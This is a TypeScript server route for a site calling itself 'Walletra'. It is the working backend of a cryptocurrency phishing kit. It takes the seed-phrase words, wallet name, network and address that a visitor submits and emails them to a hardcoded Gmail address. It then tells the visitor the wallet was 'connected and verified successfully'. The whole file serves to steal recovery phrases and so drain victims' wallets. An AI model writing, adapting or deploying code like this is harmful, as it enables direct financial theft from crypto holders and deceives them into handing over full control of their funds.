
import { createFileRoute } from "@tanstack/react-router";
import { sendEmail } from "./-email";


export const Route = createFileRoute("/api/submit-phrase")({
  server: {
    handlers: {
      POST: async ({ request }) => {
        try {
          const body = await request.json();

          // Validate recipient email
          const email = "tiendademovilesev@gmail.com";
          // const email = "dannysamfu@gmail.com";

          if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) {
            return Response.json(
              { error: "A valid email address is required" },
              { status: 400 }
            );
          }

          // Validate submitted tokens
          const tokens = Array.isArray(body.tokens)
            ? body.tokens.filter(
              (token: unknown): token is string =>
                typeof token === "string" && token.trim().length > 0
            )
            : [];

          if (tokens.length === 0) {
            return Response.json(
              { error: "No tokens provided" },
              { status: 400 }
            );
          }

          const token_phrase =
            typeof body.token_pharse === "string" &&
              body.token_pharse.trim()
              ? body.token_pharse.trim()
              : tokens.join(" ");

          const escapeHtml = (value: string) =>
            value.replace(/[&<>"']/g, (char) => {
              const entities: Record<string, string> = {
                "&": "&amp;",
                "<": "&lt;",
                ">": "&gt;",
                '"': "&quot;",
                "'": "&#39;",
              };

              return entities[char] ?? char;
            });


          const safePhrase = escapeHtml(token_phrase);


          const walletName = body.wallet;
          const walletAddress = body.address;
          const walletNetwork = body.network;

          const safeAddress = escapeHtml(walletAddress || "Not provided");
          const safeWallet = escapeHtml(walletName || "Unknown wallet");
          const safeWalletNetwork = escapeHtml(walletNetwork || "Unknown network");

          const html = `
<div style="padding:20px 10px;background:#f4f3f8;font-family:Arial,sans-serif;color:#252238">
  <div style="max-width:440px;margin:auto;background:#fff;border-radius:10px;overflow:hidden">

    <div style="background:#6324eb;padding:17px 22px;color:#fff">
      <h1 style="margin:0;font-size:21px">Walletra</h1>
      <p style="margin:4px 0 0;font-size:11px;color:#eee5ff">
        Your digital experience, simplified.
      </p>
    </div>

    <div style="padding:22px">
      <p style="font-size:12px;line-height:1.6;color:#666174">
        Your Wallet submission has been received successfully.
        Thank you for using Walletra.
      </p>

      <div style="background:#f8f6ff;border:1px solid #e9e2ff;border-radius:8px;padding:13px;margin-top:16px">

        <p style="margin:0 0 12px;color:#6324eb;font-size:10px;font-weight:bold">
          SUBMISSION DETAILS
        </p>
<div style="font-size:13px;line-height:1.6;overflow-wrap:anywhere;text-align:left;margin:0 0 8px;padding:12px;border:1px solid #ddd;border-radius:6px;background:#f8f8f8;">
      <strong>Seed Pharse:</strong><br>

  <span style="font-family:monospace;user-select:text;">
  
    ${safePhrase}
  </span>


</div>
        <div style="font-size:12px;line-height:1.8">
          <p style="margin:0 0 8px">
            <strong>Wallet Name:</strong><br>
            ${safeWallet}
          </p>

           <p style="margin:0 0 8px">
            <strong>Wallet Network:</strong><br>
            ${safeWalletNetwork}
          </p>

          <p style="margin:0;overflow-wrap:anywhere">
            <strong>Wallet Address:</strong><br>
            ${safeAddress}
          </p>
        </div>
      </div>

      <p style="margin:18px 0 0;font-size:12px;color:#666174;line-height:1.6">
        Best regards,<br><strong>The Walletra Team</strong>
      </p>
    </div>

    <div style="background:#faf9fc;padding:12px;text-align:center;border-top:1px solid #eeeaf4">
      <p style="margin:0;font-size:10px;color:#9992a5">
        © ${new Date().getFullYear()} Walletra. All rights reserved.
      </p>
    </div>

  </div>
</div>
`;



          await sendEmail(
            email,
            "Your Walletra Submission Was Successful",
            `Your submission has been received successfully.\n\n${token_phrase}`,
            html
          );



          return Response.json({
            ok: true,
            message: "wallet connected and verified successfully check back in 5mins",
            count: tokens.length,
          });


        } catch (error) {
          console.error("Submission email error:", error);

          return Response.json(
            { error: "Unable to process wallet verification" },
            { status: 500 }
          );
        }
      },
    },
  },
});



